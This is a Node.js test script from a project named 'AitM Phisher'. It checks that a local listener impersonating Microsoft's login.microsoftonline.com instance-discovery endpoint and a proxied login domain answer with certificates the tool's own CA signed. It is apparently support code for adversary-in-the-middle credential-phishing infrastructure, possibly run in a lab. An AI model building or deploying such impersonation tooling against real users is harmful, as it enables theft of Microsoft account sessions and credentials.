'use strict';
// Verify the local AAD instance-discovery listener answers on 127.0.0.1:443 with
// a certificate the app CA signed (so the browser, which trusts the app CA, is
// happy after lab-setup maps login.microsoftonline.com to loopback).

const https = require('https');
const fs = require('fs');
const path = require('path');
const { Engine } = require('../src/main/engine.js');

const APPDATA = process.env.APPDATA;
const setup = JSON.parse(fs.readFileSync(path.join(APPDATA, 'AitM Phisher', 'data', 'setup.json'), 'utf8'));
const CA = fs.readFileSync(path.join(APPDATA, 'AitM Phisher', 'certs', 'ca.pem'));

(async () => {
  const dataDir = path.join(__dirname, '..', '.tmp', 'verify-aad-data');
  fs.rmSync(dataDir, { recursive: true, force: true });
  const engine = new Engine({
    root: path.resolve(__dirname, '..'), dataDir,
    certDir: path.join(APPDATA, 'AitM Phisher', 'certs'),
    phishletDir: path.resolve(__dirname, '..', 'phishlets'),
    baseDomain: setup.baseDomain, httpsPort: setup.httpsPort, httpPort: setup.httpPort,
    openExternal: async () => {}
  });
  engine.on('log', (e) => { if (/AAD instance discovery/.test(e.message || '')) console.log('[log]', e.message); });
  await engine.start();
  const st = engine.status();
  console.log('aadDiscoveryPort =', st.aadDiscoveryPort);

  const authz = `https://login.${setup.baseDomain}:${setup.httpsPort}/organizations/oauth2/v2.0/authorize`;
  const p = `/common/discovery/instance?api-version=1.1&authorization_endpoint=${encodeURIComponent(authz)}`;
  const res = await new Promise((resolve) => {
    const r = https.get({ host: '127.0.0.1', port: 443, servername: 'login.microsoftonline.com', path: p, ca: CA,
      headers: { host: 'login.microsoftonline.com', accept: 'application/json' } }, (rs) => {
      const auth = rs.socket ? rs.socket.authorized : null;
      const status = rs.statusCode;
      const ch = []; rs.on('data', (c) => ch.push(c));
      rs.on('end', () => resolve({ status, body: Buffer.concat(ch).toString('utf8'), auth }));
    });
    r.on('error', (e) => resolve({ error: e.message }));
    r.setTimeout(8000, () => { r.destroy(); resolve({ error: 'timeout' }); });
  });
  console.log('status =', res.status, 'tlsAuthorized =', res.auth, 'sni =', res.host, res.error ? 'ERR ' + res.error : '');
  if (res.body) {
    const j = JSON.parse(res.body);
    console.log('aliases =', JSON.stringify(j.metadata.flatMap((m) => m.aliases).slice(0, 4)));
    console.log('has authority =', j.metadata.some((m) => m.aliases.includes(`login.${setup.baseDomain}:${setup.httpsPort}`)));
  }

  // MSAL's next step: the authority's openid-configuration, served by our proxy.
  for (const wk of ['/organizations/v2.0/.well-known/openid-configuration', '/common/v2.0/.well-known/openid-configuration']) {
    const r = await new Promise((resolve) => {
      const rq = https.get({ host: '127.0.0.1', port: setup.httpsPort, servername: `login.${setup.baseDomain}`, path: wk, ca: CA,
        headers: { host: `login.${setup.baseDomain}:${setup.httpsPort}`, accept: 'application/json', origin: `https://outlook.cloud.${setup.baseDomain}:${setup.httpsPort}`, referer: `https://outlook.cloud.${setup.baseDomain}:${setup.httpsPort}/mail/`, 'sec-fetch-dest': 'empty', 'sec-fetch-mode': 'cors', 'sec-fetch-site': 'same-site' } }, (rs) => {
        const ch = []; rs.on('data', (c) => ch.push(c));
        rs.on('end', () => resolve({ status: rs.statusCode, body: Buffer.concat(ch).toString('utf8') }));
      });
      rq.on('error', (e) => resolve({ error: e.message }));
      rq.setTimeout(15000, () => { rq.destroy(); resolve({ error: 'timeout' }); });
    });
    console.log('well-known', wk, '->', r.status, r.error ? 'ERR ' + r.error : (r.body || '').slice(0, 90).replace(/\s+/g, ' '));
  }
  await engine.stop();
  process.exit(0);
})().catch((e) => { console.error('FATAL', e); process.exit(1); });
